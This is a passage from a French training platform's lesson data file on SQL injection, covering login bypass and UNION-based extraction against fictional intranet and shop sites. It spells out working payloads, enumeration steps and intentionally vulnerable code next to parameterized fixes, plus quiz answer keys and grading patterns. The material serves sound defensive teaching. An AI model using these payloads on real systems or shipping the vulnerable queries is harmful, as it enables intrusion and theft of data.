// Parcours 1 — « Injections & Fondamentaux » : 7 leçons complètes.
// Contrat de types : voir ./types.ts (interface LeconSeed).
// Ton pédagogique et éthique, 100 % simulé, aucun contenu offensif opérationnel.
import type { LeconSeed } from "../types";

export const parcours1Lecons: LeconSeed[] = [
  {
    slug: "sqli-auth-bypass",
    title: "Injection SQL — Contournement d'authentification",
    category: "Injections & Fondamentaux",
    difficulty: "DEBUTANT",
    xpReward: 100,
    estimatedMinutes: 15,
    order: 1,
    summary:
      "Contournez l'authentification du portail intranet d'Orion Corp avec une injection SQL classique, puis blindez le code avec des requêtes préparées. La faille la plus célèbre du Web, référence OWASP Top 10 : A03:2021 – Injection, expliquée de la charge utile au correctif.",
    content: {
      contexte:
        "Vous êtes consultant en sécurité pour Orion Corp, un groupe industriel de 4 000 salariés. Leur portail intranet vient d'être redéployé et le RSSI soupçonne une faille sur la page de connexion : deux tentatives d'accès anormales ont été détectées cette nuit. Votre mission : prouver qu'un attaquant peut entrer dans l'intranet sans connaître le moindre mot de passe, puis corriger le code côté serveur.",
      mission:
        "Contournez l'authentification administrateur sans connaître le mot de passe : trouvez la charge utile (payload) SQL à saisir dans le formulaire pour ouvrir la session admin.",
      simulation: {
        siteUrl: "https://intranet.orion-corp.local/connexion",
        siteTitre: "Orion Corp — Portail Intranet",
        siteDescription: "Espace sécurisé réservé aux employés. Identifiez-vous pour accéder aux ressources internes.",
        type: "connexion",
        bouton: "Se connecter",
        champs: [
          { nom: "email", label: "Adresse e-mail professionnelle", placeholder: "prenom.nom@orion-corp.fr" },
          { nom: "motdepasse", label: "Mot de passe", placeholder: "••••••••" },
        ],
        champValidation: "formulaire",
        patternsReussite: ["'(\\s*(or|ou)\\s+)", "--\\s*$", "'\\s*or\\s*1\\s*=\\s*1\\s*"],
        messageSucces: "Connexion réussie — Bienvenue sur le portail d'administration !",
        donneesExtraites: [
          "Utilisateur authentifié : admin@orion-corp.fr (ID 1, rôle : ADMIN)",
          "Session ouverte sans vérification de mot de passe",
          "Accès accordé : dossiers RH, contrats fournisseurs, base clients (12 483 fiches)",
        ],
        devtools: {
          methode: "POST",
          url: "https://intranet.orion-corp.local/api/auth",
          statutSucces: 200,
          corpsSucces:
            '{\n  "statut": "ok",\n  "utilisateur": {\n    "id": 1,\n    "email": "admin@orion-corp.fr",\n    "role": "ADMIN"\n  },\n  "token": "eyJhbGciOi... (JWT admin)"\n}',
          statutEchec: 401,
          corpsEchec: '{\n  "statut": "erreur",\n  "message": "Identifiants incorrects."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Requête SQL construite par le serveur (Node.js + mysql2)",
        explication:
          "Le serveur concatène directement les valeurs saisies dans la requête SQL. Votre apostrophe ferme la chaîne de caractères prématurément, et votre « OR '1'='1' » transforme la condition en vérité permanente : toute la table est considérée comme un identifiant valide.",
        lignes: [
          { texte: "// src/routes/auth.js — code vulnérable du serveur", type: "commentaire" },
          { texte: "const sql = \"SELECT * FROM utilisateurs", type: "normal" },
          { texte: "  WHERE email = '\" + email + \"'", type: "normal" },
          { texte: "  AND motdepasse = '\" + motdepasse + \"'\";", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeurs reçues du formulaire :", type: "commentaire" },
          { texte: "email      = ' OR '1'='1", type: "injecte" },
          { texte: "motdepasse = (champ vide)", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "SELECT * FROM utilisateurs WHERE email = '' OR '1'='1' AND motdepasse = ''", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "1 ligne retournée → session ADMIN ouverte", type: "resultat" },
        ],
      },
      theorie: {
        titre: "L'injection SQL : quand vos données deviennent du code",
        paragraphs: [
          "Une injection SQL se produit chaque fois qu'une valeur saisie par l'utilisateur est collée directement dans une requête SQL. Le SGBD ne sait pas distinguer « la donnée » du « code » : votre apostrophe est interprétée comme une fin de chaîne SQL, et ce qui suit devient de la logique exécutable par la base.",
          "Le payload « ' OR '1'='1 » ferme la chaîne, ajoute une condition toujours vraie, et neutralise le reste de la requête. Le serveur pense recevoir un identifiant valide : la première ligne de la table est renvoyée, souvent celle du compte admin. D'autres payloads permettent de lire toute la base (UNION SELECT), d'en exfiltrer la structure (information_schema) ou même d'effacer des tables (DROP).",
          "Cette faille est classée « OWASP Top 10 : A03:2021 – Injection » et décrite précisément par « CWE-89 : Improper Neutralization of Special Elements used in an SQL Command » : les éléments spéciaux — ici l'apostrophe — ne sont pas neutralisés avant d'atteindre le moteur SQL. Elle touche tous les SGBD (MySQL, PostgreSQL, SQL Server, Oracle) et tous les langages, depuis 1998.",
          "La défense universelle est la requête préparée : la structure SQL est envoyée d'abord, les valeurs ensuite, dans des canaux séparés. La base sait alors qu'un apostrophe dans une valeur est un caractère ordinaire, jamais du code. Complétez-la par une défense en profondeur : validation des entrées en liste blanche, compte de base de données au moindre privilège, messages d'erreur génériques et journalisation des tentatives.",
        ],
        impact: [
          "Fuite massive de données personnelles (clients, employés, santé, bancaire) — amende RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Usurpation de comptes privilégiés : l'attaquant devient administrateur de votre application.",
          "Modification ou destruction de données : requêtes UPDATE/DELETE/DROP exécutées à distance.",
          "Pivot vers l'infrastructure interne : la base de données est souvent un poste d'attaque vers le réseau interne.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — concaténation (Express + mysql2)",
            codeVulnere:
              "app.post('/api/auth', async (req, res) => {\n  const { email, motdepasse } = req.body;\n  const sql = \"SELECT * FROM utilisateurs WHERE email = '\" + email +\n    \"' AND motdepasse = '\" + motdepasse + \"'\";\n\n  const [lignes] = await db.query(sql);\n  if (lignes.length === 0) {\n    return res.status(401).json({ message: 'Identifiants incorrects.' });\n  }\n  res.json({ utilisateur: lignes[0] });\n});",
            titreSecurise: "Sécurisé — requête préparée",
            codeSecurise:
              "app.post('/api/auth', async (req, res) => {\n  const { email, motdepasse } = req.body;\n\n  // ? = emplacement des paramètres, jamais de concaténation\n  const sql = 'SELECT * FROM utilisateurs WHERE email = ? AND motdepasse = ?';\n  const [lignes] = await db.query(sql, [email, motdepasse]);\n\n  if (lignes.length === 0) {\n    return res.status(401).json({ message: 'Identifiants incorrects.' });\n  }\n  // Bonus : comparez un hash bcrypt, jamais un mot de passe en clair\n  const ok = await bcrypt.compare(motdepasse, lignes[0].motdepasse);\n  if (!ok) return res.status(401).json({ message: 'Identifiants incorrects.' });\n\n  res.json({ utilisateur: { id: lignes[0].id, email: lignes[0].email } });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — PDO avec interpolation de chaîne",
            codeVulnere:
              "$email = $_POST['email'];\n$motdepasse = $_POST['motdepasse'];\n\n$sql = \"SELECT * FROM utilisateurs WHERE email = '$email' AND motdepasse = '$motdepasse'\";\n$resultat = $pdo->query($sql)->fetch();\n\nif (!$resultat) {\n    http_response_code(401);\n    echo json_encode(['message' => 'Identifiants incorrects.']);\n    exit;\n}\necho json_encode(['utilisateur' => $resultat]);",
            titreSecurise: "Sécurisé — PDO avec paramètres nommés",
            codeSecurise:
              "$email = $_POST['email'];\n$motdepasse = $_POST['motdepasse'];\n\n$stmt = $pdo->prepare(\n    'SELECT * FROM utilisateurs WHERE email = :email AND motdepasse = :mdp'\n);\n$stmt->execute(['email' => $email, 'mdp' => $motdepasse]);\n$resultat = $stmt->fetch();\n\nif (!$resultat || !password_verify($motdepasse, $resultat['motdepasse'])) {\n    http_response_code(401);\n    echo json_encode(['message' => 'Identifiants incorrects.']);\n    exit;\n}\necho json_encode(['utilisateur' => ['id' => $resultat['id'], 'email' => $resultat['email']]]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — f-string dans la requête",
            codeVulnere:
              "@app.post('/api/auth')\ndef authentification():\n    email = request.form['email']\n    motdepasse = request.form['motdepasse']\n\n    # JAMAIS de f-string dans du SQL !\n    curseur.execute(f\"SELECT * FROM utilisateurs WHERE email = '{email}' AND motdepasse = '{motdepasse}'\")\n    utilisateur = curseur.fetchone()\n\n    if utilisateur is None:\n        return {'message': 'Identifiants incorrects.'}, 401\n    return {'utilisateur': utilisateur}",
            titreSecurise: "Sécurisé — paramètres %s de psycopg2",
            codeSecurise:
              "@app.post('/api/auth')\ndef authentification():\n    email = request.form['email']\n    motdepasse = request.form['motdepasse']\n\n    # %s = paramètre, la valeur est envoyée séparément par le driver\n    curseur.execute(\n        'SELECT * FROM utilisateurs WHERE email = %s AND motdepasse = %s',\n        (email, motdepasse),\n    )\n    utilisateur = curseur.fetchone()\n\n    if utilisateur is None or not bcrypt.checkpw(motdepasse.encode(), utilisateur['motdepasse'].encode()):\n        return {'message': 'Identifiants incorrects.'}, 401\n    return {'utilisateur': {'id': utilisateur['id'], 'email': utilisateur['email']}}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — Statement avec concaténation",
            codeVulnere:
              "String email = request.getParameter(\"email\");\nString motdepasse = request.getParameter(\"motdepasse\");\n\nString sql = \"SELECT * FROM utilisateurs WHERE email = '\" + email\n    + \"' AND motdepasse = '\" + motdepasse + \"'\";\nStatement stmt = connexion.createStatement();\nResultSet rs = stmt.executeQuery(sql);\n\nif (rs.next()) {\n    response.getWriter().print(\"{\" + \"utilisateur\" + \": \" + rs.getString(\"email\") + \"}\");\n} else {\n    response.sendError(401, \"Identifiants incorrects.\");\n}",
            titreSecurise: "Sécurisé — PreparedStatement",
            codeSecurise:
              "String email = request.getParameter(\"email\");\nString motdepasse = request.getParameter(\"motdepasse\");\n\nString sql = \"SELECT * FROM utilisateurs WHERE email = ? AND motdepasse = ?\";\nPreparedStatement stmt = connexion.prepareStatement(sql);\nstmt.setString(1, email);\nstmt.setString(2, motdepasse);\nResultSet rs = stmt.executeQuery();\n\nif (rs.next()) {\n    response.getWriter().print(\"{\\\"email\\\": \\\"\" + rs.getString(\"email\") + \"\\\"}\");\n} else {\n    response.sendError(401, \"Identifiants incorrects.\");\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le code du serveur dans l'éditeur. Le correctif attendu remplace la concaténation par une requête préparée avec des paramètres. Cliquez ensuite sur « Tester mon correctif » pour lancer la batterie de tests : l'attaque doit échouer et la connexion légitime doit toujours fonctionner.",
        codeVulnere: {
          nodejs:
            "app.post('/api/auth', async (req, res) => {\n  const { email, motdepasse } = req.body;\n\n  // TODO CORRIGE : cette requête est injectable\n  const sql = \"SELECT * FROM utilisateurs WHERE email = '\" + email + \"' AND motdepasse = '\" + motdepasse + \"'\";\n  const [lignes] = await db.query(sql);\n\n  if (lignes.length === 0) {\n    return res.status(401).json({ message: 'Identifiants incorrects.' });\n  }\n  res.json({ utilisateur: lignes[0] });\n});",
          php:
            "$email = $_POST['email'];\n$motdepasse = $_POST['motdepasse'];\n\n// TODO CORRIGE : cette requête est injectable\n$sql = \"SELECT * FROM utilisateurs WHERE email = '$email' AND motdepasse = '$motdepasse'\";\n$resultat = $pdo->query($sql)->fetch();\n\nif (!$resultat) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['utilisateur' => $resultat]);",
          python:
            "@app.post('/api/auth')\ndef authentification():\n    email = request.form['email']\n    motdepasse = request.form['motdepasse']\n\n    # TODO CORRIGE : cette requête est injectable\n    curseur.execute(f\"SELECT * FROM utilisateurs WHERE email = '{email}' AND motdepasse = '{motdepasse}'\")\n    utilisateur = curseur.fetchone()\n\n    if utilisateur is None:\n        return {'message': 'Identifiants incorrects.'}, 401\n    return {'utilisateur': utilisateur}",
          java:
            "String email = request.getParameter(\"email\");\nString motdepasse = request.getParameter(\"motdepasse\");\n\n// TODO CORRIGE : cette requête est injectable\nString sql = \"SELECT * FROM utilisateurs WHERE email = '\" + email + \"' AND motdepasse = '\" + motdepasse + \"'\";\nStatement stmt = connexion.createStatement();\nResultSet rs = stmt.executeQuery(sql);\n\nif (rs.next()) {\n    response.getWriter().print(\"Session ouverte\");\n} else {\n    response.sendError(401, \"Identifiants incorrects.\");\n}",
        },
        codeSolution: {
          nodejs:
            "app.post('/api/auth', async (req, res) => {\n  const { email, motdepasse } = req.body;\n\n  const sql = 'SELECT * FROM utilisateurs WHERE email = ? AND motdepasse = ?';\n  const [lignes] = await db.query(sql, [email, motdepasse]);\n\n  if (lignes.length === 0) {\n    return res.status(401).json({ message: 'Identifiants incorrects.' });\n  }\n  res.json({ utilisateur: lignes[0] });\n});",
          php:
            "$email = $_POST['email'];\n$motdepasse = $_POST['motdepasse'];\n\n$stmt = $pdo->prepare('SELECT * FROM utilisateurs WHERE email = :email AND motdepasse = :mdp');\n$stmt->execute(['email' => $email, 'mdp' => $motdepasse]);\n$resultat = $stmt->fetch();\n\nif (!$resultat) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['utilisateur' => $resultat]);",
          python:
            "@app.post('/api/auth')\ndef authentification():\n    email = request.form['email']\n    motdepasse = request.form['motdepasse']\n\n    curseur.execute(\n        'SELECT * FROM utilisateurs WHERE email = %s AND motdepasse = %s',\n        (email, motdepasse),\n    )\n    utilisateur = curseur.fetchone()\n\n    if utilisateur is None:\n        return {'message': 'Identifiants incorrects.'}, 401\n    return {'utilisateur': utilisateur}",
          java:
            "String email = request.getParameter(\"email\");\nString motdepasse = request.getParameter(\"motdepasse\");\n\nString sql = \"SELECT * FROM utilisateurs WHERE email = ? AND motdepasse = ?\";\nPreparedStatement stmt = connexion.prepareStatement(sql);\nstmt.setString(1, email);\nstmt.setString(2, motdepasse);\nResultSet rs = stmt.executeQuery();\n\nif (rs.next()) {\n    response.getWriter().print(\"Session ouverte\");\n} else {\n    response.sendError(401, \"Identifiants incorrects.\");\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucune concaténation de variable d'entrée dans la requête", type: "interdit", pattern: "\\+\\s*(email|motdepasse|req\\.(body|query))" },
            { description: "Aucune interpolation de template literal dans la requête", type: "interdit", pattern: "\\$\\{\\s*(email|motdepasse|password)" },
            { description: "Utilisation d'une requête préparée (prepare/execute ou paramètres ?)", type: "requis", pattern: "prepare\\s*\\(|execute\\s*\\(|query\\s*\\([^)]*\\[" },
          ],
          php: [
            { description: "Aucune interpolation de superglobale dans la chaîne SQL", type: "interdit", pattern: "\"[^\"\\n]*\\$(email|motdepasse)" },
            { description: "Utilisation de prepare() puis execute()", type: "requis", pattern: "prepare\\s*\\(" },
            { description: "Les valeurs passent par des paramètres (execute/bind_param)", type: "requis", pattern: "execute\\s*\\(|bind_param\\s*\\(" },
          ],
          python: [
            { description: "Aucune f-string contenant les entrées utilisateur", type: "interdit", pattern: "f\\s*[\"'][^\"']*\\{(email|motdepasse|password)" },
            { description: "Aucune concaténation d'entrée utilisateur", type: "interdit", pattern: "\\+\\s*(email|motdepasse|password|request\\.(form|args|json))" },
            { description: "Paramètres passés séparément à execute()", type: "requis", pattern: "execute\\s*\\([^,)]+\\s*,\\s*\\(|%s" },
          ],
          java: [
            { description: "Aucune concaténation de paramètres HTTP dans le SQL", type: "interdit", pattern: "\"\\s*\\+\\s*(email|motdepasse|password|request\\.getParameter)" },
            { description: "Utilisation de PreparedStatement", type: "requis", pattern: "prepareStatement\\s*\\(" },
            { description: "Valeurs liées via setString/setInt", type: "requis", pattern: "setString\\s*\\(|setInt\\s*\\(" },
          ],
        },
      },
      indices: [
        "Concentrez-vous sur le champ « Adresse e-mail professionnelle » : le serveur assemble la requête SQL en collant vos saisies telles quelles. Que se passe-t-il si une apostrophe y apparaît ?",
        "Fermez la chaîne SQL avec une apostrophe, puis ajoutez une condition toujours vraie pour court-circuiter la vérification du mot de passe. Un commentaire SQL (-- ) peut masquer la fin de la requête.",
        "Payload exact à saisir dans le champ e-mail (mot de passe laissé vide) : ' OR '1'='1 — puis cliquez sur « Se connecter ».",
      ],
      memo:
        "# Mémo — Injection SQL : contournement d'authentification\n\n## Reconnaissance\n- Test rapide : une apostrophe `'` dans chaque champ → erreur SQL 500 ?\n- Réponse différente selon la saisie → comportement injectable probable.\n\n## Payloads clés\n- `' OR '1'='1` : condition toujours vraie, session ouverte sans mot de passe.\n- `' OR 1=1 --` : variante avec commentaire de fin.\n- `' OR 'a'='a` : variante textuelle qui passe les filtres naïfs anti-1=1.\n\n## Impact\n- Prise de contrôle de comptes privilégiés (admin, RH, direction).\n- Exfiltration puis destruction de données : RGPD jusqu'à 20 M€ ou 4 % du CA mondial (article 83).\n- Références : OWASP Top 10 : A03:2021 – Injection ; CWE-89 : Improper Neutralization of Special Elements used in an SQL Command.\n\n## Défense (à appliquer partout)\n1. **Requêtes préparées** : `?` (Node/Java), `%s` (Python), `:nom` (PHP/PDO). Jamais de concaténation.\n2. **ORM paramétrant par défaut** : Prisma, SQLAlchemy, Hibernate.\n3. **Validation en liste blanche** des entrées + longueur maximale.\n4. **Moindre privilège** : l'application se connecte sans droits DROP/ALTER.\n5. **Journalisation + WAF** en complément, jamais en remplacement du correctif.\n\n> « Réflexe Blue Team : si une chaîne SQL contient une variable, une f-string ou un signe +, ce n'est pas un style de code, c'est un bug de sécurité. »",
    },
    quiz: [
      {
        question: "Qu'est-ce qui rend une requête SQL injectable ?",
        options: [
          "L'utilisation d'une base de données PostgreSQL",
          "La concaténation directe de données utilisateur dans la requête",
          "Le fait de faire plusieurs requêtes dans le même contrôleur",
          "L'absence d'un fichier .env",
        ],
        correctIndex: 1,
        explanation:
          "Une requête devient injectable dès qu'une valeur externe (formulaire, URL, en-tête) est collée dans le texte SQL — c'est la définition même de la CWE-89. Le problème est la construction de la chaîne, pas le SGBD utilisé ni la gestion des secrets.",
      },
      {
        question: "Que fait le payload « ' OR '1'='1 » dans une requête de connexion ?",
        options: [
          "Il chiffre le mot de passe avant l'envoi",
          "Il vide la table utilisateurs",
          "Il ferme la chaîne SQL et ajoute une condition toujours vraie, neutralisant le reste de la requête",
          "Il déclenche une erreur 500 qui masque la connexion",
        ],
        correctIndex: 2,
        explanation:
          "L'apostrophe ferme la chaîne SQL, « OR '1'='1' » est toujours vrai, donc la clause WHERE est satisfaite sans mot de passe valide : la première ligne de la table est renvoyée. La table n'est ni vidée ni chiffrée : c'est une lecture logique, pas une destruction.",
      },
      {
        question: "Pourquoi les requêtes préparées neutralisent-elles l'injection ?",
        options: [
          "Elles échappent tous les caractères dangereux automatiquement avec addslashes",
          "Elles envoient la structure SQL et les valeurs dans des canaux séparés : les valeurs ne sont jamais interprétées comme du code",
          "Elles limitent la longueur des champs saisis",
          "Elles sont exécutées plus vite, laissant moins de temps à l'attaquant",
        ],
        correctIndex: 1,
        explanation:
          "La requête préparée est analysée par le SGBD avant l'arrivée des valeurs : un apostrophe dans une valeur reste un caractère ordinaire. addslashes est au contraire une technique d'échappement manuel connue pour ses contournements d'encodage.",
      },
      {
        question: "Un WAF (pare-feu applicatif) qui bloque « OR 1=1 » suffit-il à corriger la faille ?",
        options: [
          "Oui, si le WAF est en mode blocage",
          "Oui, à condition de bloquer aussi les guillemets",
          "Non : le WAF est une couche de détection, le correctif reste la requête préparée dans le code",
          "Non : les WAF ne fonctionnent pas sur les requêtes POST",
        ],
        correctIndex: 2,
        explanation:
          "Un WAF peut être contourné par des encodages et des syntaxes alternatives : c'est un rempart complémentaire du modèle défense en profondeur, jamais un substitut au correctif applicatif. Les WAF inspectent aussi bien les requêtes POST que GET.",
      },
    ],
  },
  {
    slug: "sqli-union-extraction",
    title: "Injection SQL UNION — Exfiltration de base de données",
    category: "Injections & Fondamentaux",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 25,
    order: 2,
    summary:
      "Faites parler la base de données de CyberTech : énumérez les colonnes avec ORDER BY, exfiltrez les comptes admin via UNION SELECT, puis corrigez le moteur de recherche. La technique d'exfiltration la plus spectaculaire du catalogue CWE-89, décortiquée pas à pas.",
    content: {
      contexte:
        "CyberTech est une boutique en ligne de matériel informatique (cybertech.local) : 12 000 références, 40 000 clients, un back-office branché sur la même base MySQL. Vous êtes mandaté avant les fêtes pour auditer le moteur de recherche du catalogue, alimenté par la requête SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%$q%'. Une capture d'écran interne montre une erreur SQL affichée en clair : le serveur renvoie ses exceptions sans filtre.",
      mission:
        "Montrez que le champ de recherche permet de lire d'autres tables : énumérez d'abord le nombre de colonnes avec ORDER BY (4 passe, 6 échoue → 5 colonnes), puis exfiltrez les identifiants de la table admin_users avec l'opérateur UNION. Payload final attendu : ' UNION SELECT null,null,username,password,null FROM admin_users--.",
      simulation: {
        siteUrl: "https://cybertech.local/recherche",
        siteTitre: "CyberTech — Boutique en ligne",
        siteDescription: "Recherchez parmi 12 000 références : composants, périphériques, réseaux.",
        type: "connexion",
        bouton: "Rechercher",
        champs: [
          { nom: "q", label: "Rechercher un produit", placeholder: "clavier mécanique" },
        ],
        champValidation: "formulaire",
        patternsReussite: ["union\\s+select", "order\\s+by\\s+\\d+"],
        messageSucces: "Recherche exécutée — des lignes hors catalogue sont apparues dans les résultats.",
        donneesExtraites: [
          "Table admin_users lue : username = admin",
          "Hash bcrypt du compte admin : $2y$10$e0MYzXyjpJS7Pd0RVvHwHe1HlCgQj8XrKt3vQ1uJmFbNc6YsDk4G",
          "Structure complète accessible via information_schema.tables",
        ],
        devtools: {
          methode: "GET",
          url: "https://cybertech.local/api/recherche?q='+UNION+SELECT+null,null,username,password,null+FROM+admin_users--",
          statutSucces: 200,
          corpsSucces:
            '{\n  "statut": "ok",\n  "total": 2,\n  "resultats": [\n    { "id": 42, "nom": "Clavier mécanique TKL", "prix": 89.90, "description": "Switches rouges, rétroéclairé", "stock": 12 },\n    { "id": null, "nom": null, "prix": "admin", "description": "$2y$10$e0MYzXyjpJS7Pd0RVvHwHe1HlCgQj8XrKt3vQ1uJmFbNc6YsDk4G", "stock": null }\n  ]\n}',
          statutEchec: 400,
          corpsEchec:
            '{\n  "statut": "erreur",\n  "exception": "SQLSyntaxErrorException : The used SELECT statements have a different number of columns"\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Requête du moteur de recherche, avant et après injection (PHP + PDO)",
        explication:
          "Le terme de recherche est collé dans le LIKE sans paramètre. Votre apostrophe ferme la valeur, puis UNION SELECT fusionne un second résultat à la requête : le SGBD exécute les deux SELECT en une fois et renvoie la table admin_users comme si c'était un produit.",
        lignes: [
          { texte: "// src/recherche.php — code vulnérable du serveur", type: "commentaire" },
          { texte: "$sql = \"SELECT id, nom, prix, description, stock", type: "normal" },
          { texte: "       FROM produits WHERE nom LIKE '\" . $q . \"'\";", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeur reçue du champ de recherche :", type: "commentaire" },
          { texte: "$q = ' UNION SELECT null,null,username,password,null FROM admin_users--", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "SELECT ... FROM produits WHERE nom LIKE '%' UNION SELECT null,null,username,password,null FROM admin_users--%'", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "Même nombre de colonnes (5) → le SGBD fusionne les deux SELECT", type: "normal" },
          { texte: "username et password de admin_users s'affichent dans les colonnes prix et description", type: "resultat" },
        ],
      },
      theorie: {
        titre: "UNION SELECT : transformer une recherche en lecteur universel",
        paragraphs: [
          "L'opérateur UNION de SQL fusionne les résultats de deux SELECT pourvu qu'ils renvoient le même nombre de colonnes. Injecté dans une requête vulnérable, il permet d'ajouter vos propres résultats à ceux de l'application : la page affiche alors des données d'autres tables, comme si c'étaient des produits. C'est la faille « OWASP Top 10 : A03:2021 – Injection » sous sa forme la plus directe, référencée « CWE-89 : Improper Neutralization of Special Elements used in an SQL Command ».",
          "La première étape est l'énumération : ORDER BY 1, ORDER BY 2… jusqu'à l'erreur « Unknown column » qui révèle le nombre exact de colonnes. On construit ensuite le UNION avec autant de null — valeur compatible avec presque tous les types — puis on remplace les null des colonnes affichées par les données visées (username, password). Le commentaire -- neutralise le reste de la requête d'origine.",
          "Une fois la cartographie établie, l'exfiltration devient industrielle : information_schema.tables et information_schema.columns révèlent tous les noms de tables et de colonnes du serveur. Si aucune donnée n'est affichée, les variantes error-based (EXTRACTVALUE, updatexml) ou boolean-based prennent le relais ; un dump automatisé avec sqlmap enchaîne ces techniques sans intervention humaine.",
          "La défense tient en une phrase : la structure SQL doit être fixe et les valeurs paramétrées. Une requête préparée transforme le payload en simple texte recherché — la boutique cherche alors honnêtement un produit nommé « ' UNION SELECT… » et ne trouve rien. Complétez avec une validation en liste blanche du terme, des messages d'erreur génériques et un compte de base au moindre privilège.",
          "La règle des identifiants dynamiques mérite une attention particulière : les noms de colonnes ou de tri ne peuvent pas passer en paramètres préparés. Ils doivent provenir d'une liste blanche strictement codée en dur, jamais d'une interpolation — c'est l'une des rares exceptions légitimes à la construction dynamique de SQL.",
        ],
        impact: [
          "Exfiltration complète : comptes clients, hashes bcrypt, historique des commandes — amende RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Vol des comptes d'administration du back-office : modification des prix, détournement des commandes et des paiements.",
          "Coût moyen mondial d'une violation de données : 4,45 M$ (étude IBM, 2023), sans compter la perte de confiance des clients e-commerce.",
          "Mise en vente des accès sur les marchés illégaux : une base marchande se monnaie dès la première heure après l'exfiltration.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — LIKE avec concaténation (Express + mysql2)",
            codeVulnere:
              "app.get('/api/recherche', async (req, res) => {\n  const q = req.query.q;\n\n  // Le terme de recherche est collé dans le LIKE\n  const sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%\" + q + \"%'\";\n  const [lignes] = await db.query(sql);\n\n  res.json({ total: lignes.length, resultats: lignes });\n});",
            titreSecurise: "Sécurisé — LIKE ? avec joker passé en paramètre",
            codeSecurise:
              "app.get('/api/recherche', async (req, res) => {\n  const q = String(req.query.q ?? '').slice(0, 80);\n\n  // Validation en liste blanche : lettres, chiffres, espaces, tirets\n  if (/[^\\w\\s.\\-]/.test(q)) {\n    return res.status(400).json({ message: 'Terme de recherche invalide.' });\n  }\n\n  // Structure SQL fixe : le joker % voyage avec la donnée, jamais dans le texte\n  const sql = 'SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE ?';\n  const [lignes] = await db.query(sql, ['%' + q + '%']);\n\n  res.json({ total: lignes.length, resultats: lignes });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — interpolation dans le LIKE",
            codeVulnere:
              "$q = $_GET['q'];\n\n$sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%$q%'\";\n$resultats = $pdo->query($sql)->fetchAll();\n\necho json_encode(['total' => count($resultats), 'resultats' => $resultats]);",
            titreSecurise: "Sécurisé — PDO préparé avec CONCAT",
            codeSecurise:
              "$q = trim((string)($_GET['q'] ?? ''));\n\nif (!preg_match('/^[\\w\\s.\\-]{1,80}$/', $q)) {\n    http_response_code(400);\n    exit;\n}\n\n$stmt = $pdo->prepare(\"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE CONCAT('%', :q, '%')\");\n$stmt->execute(['q' => $q]);\n$resultats = $stmt->fetchAll();\n\necho json_encode(['total' => count($resultats), 'resultats' => $resultats]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — f-string dans le LIKE",
            codeVulnere:
              "@app.get('/api/recherche')\ndef recherche():\n    q = request.args.get('q', '')\n\n    # f-string : le terme devient du SQL exécutable\n    curseur.execute(f\"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%{q}%'\")\n    resultats = curseur.fetchall()\n\n    return {'total': len(resultats), 'resultats': resultats}",
            titreSecurise: "Sécurisé — paramètre %s et joker dans la valeur",
            codeSecurise:
              "@app.get('/api/recherche')\ndef recherche():\n    q = str(request.args.get('q', ''))[:80]\n\n    if not re.fullmatch(r'[\\w\\s.\\-]{1,80}', q):\n        return {'message': 'Terme de recherche invalide.'}, 400\n\n    # Le joker % est concaténé à la VALEUR, pas au SQL\n    curseur.execute(\n        'SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE %s',\n        ('%' + q + '%',),\n    )\n    resultats = curseur.fetchall()\n\n    return {'total': len(resultats), 'resultats': resultats}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — concaténation Spring/JDBC",
            codeVulnere:
              "@GetMapping(\"/api/recherche\")\npublic Map<String, Object> recherche(@RequestParam String q) {\n    String sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%\" + q + \"%'\";\n\n    List<Map<String, Object>> resultats = jdbcTemplate.queryForList(sql);\n    return Map.of(\"total\", resultats.size(), \"resultats\", resultats);\n}",
            titreSecurise: "Sécurisé — paramètre ? et validation",
            codeSecurise:
              "@GetMapping(\"/api/recherche\")\npublic Map<String, Object> recherche(@RequestParam String q) {\n    if (!q.matches(\"[\\\\w\\\\s.\\\\-]{1,80}\")) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Terme de recherche invalide.\");\n    }\n\n    String sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE CONCAT('%', ?, '%')\";\n    List<Map<String, Object>> resultats = jdbcTemplate.queryForList(sql, q);\n    return Map.of(\"total\", resultats.size(), \"resultats\", resultats);\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le moteur de recherche dans l'éditeur. Le correctif attendu passe le joker % en paramètre (jamais dans le texte SQL) et valide le terme de recherche avant toute requête. La recherche légitime « clavier mécanique » doit continuer à fonctionner après votre correctif.",
        codeVulnere: {
          nodejs:
